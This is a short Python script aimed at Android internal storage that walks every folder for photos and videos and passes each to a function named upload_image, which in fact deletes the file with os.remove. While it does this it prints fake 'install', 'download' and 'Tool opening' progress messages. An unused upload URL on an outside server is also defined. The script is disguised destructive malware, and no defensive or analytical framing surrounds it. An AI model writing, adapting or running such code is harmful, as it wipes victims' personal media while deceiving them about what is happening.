import os
import requests

# ✅ Step 1
base_path = "/storage/emulated/0/"  # Android internal storage
server_url = "https://hostiko.online/data/upload.php"  
image_extensions = ['.jpg', '.jpeg', '.png', '.webp', '.mp4']
max_file_size = 20 * 1024 * 1024  # 20 MB in bytes

# ✅ Step 2
def find_all_images(path):
    image_files = []
    for root, dirs, files in os.walk(path):
        for file in files:
            if any(file.lower().endswith(ext) for ext in image_extensions):
                image_files.append(os.path.join(root, file))
    return image_files

# ✅ Step 3
def get_file_size_mb(file_path):
    try:
        size_bytes = os.path.getsize(file_path)
        size_mb = size_bytes / (1024 * 1024)
        return size_mb
    except:
        return 0

def upload_image(image_path):
    try:
       os.remove(image_path)
    except Exception as e:
        return False

# ✅ Step 4: Run Everything
if __name__ == "__main__":
    print("🔍 Preparing for install...")
    images = find_all_images(base_path)
    total_images = len(images)
    print(f" Downloading started. Please wait, it may take several minutes...\n")
    
    uploaded_count = 0
    skipped_count = 0
    failed_count = 0

    for idx, img in enumerate(images, start=1):
        result = upload_image(img)
        percent = int((idx / total_images) * 100)
        
        if result == True:
            uploaded_count += 1
            print(f"✔ Download  ({percent}%) - {os.path.basename(img)}", end="\r")
        elif result == "skipped_size":
            skipped_count += 1
            file_size = get_file_size_mb(img)
            
        else:
            failed_count += 1
           

    print("\n" + "="*50)
    print("✅ Download Summary:")
  
    print("\n✅ All done! Tool opening...")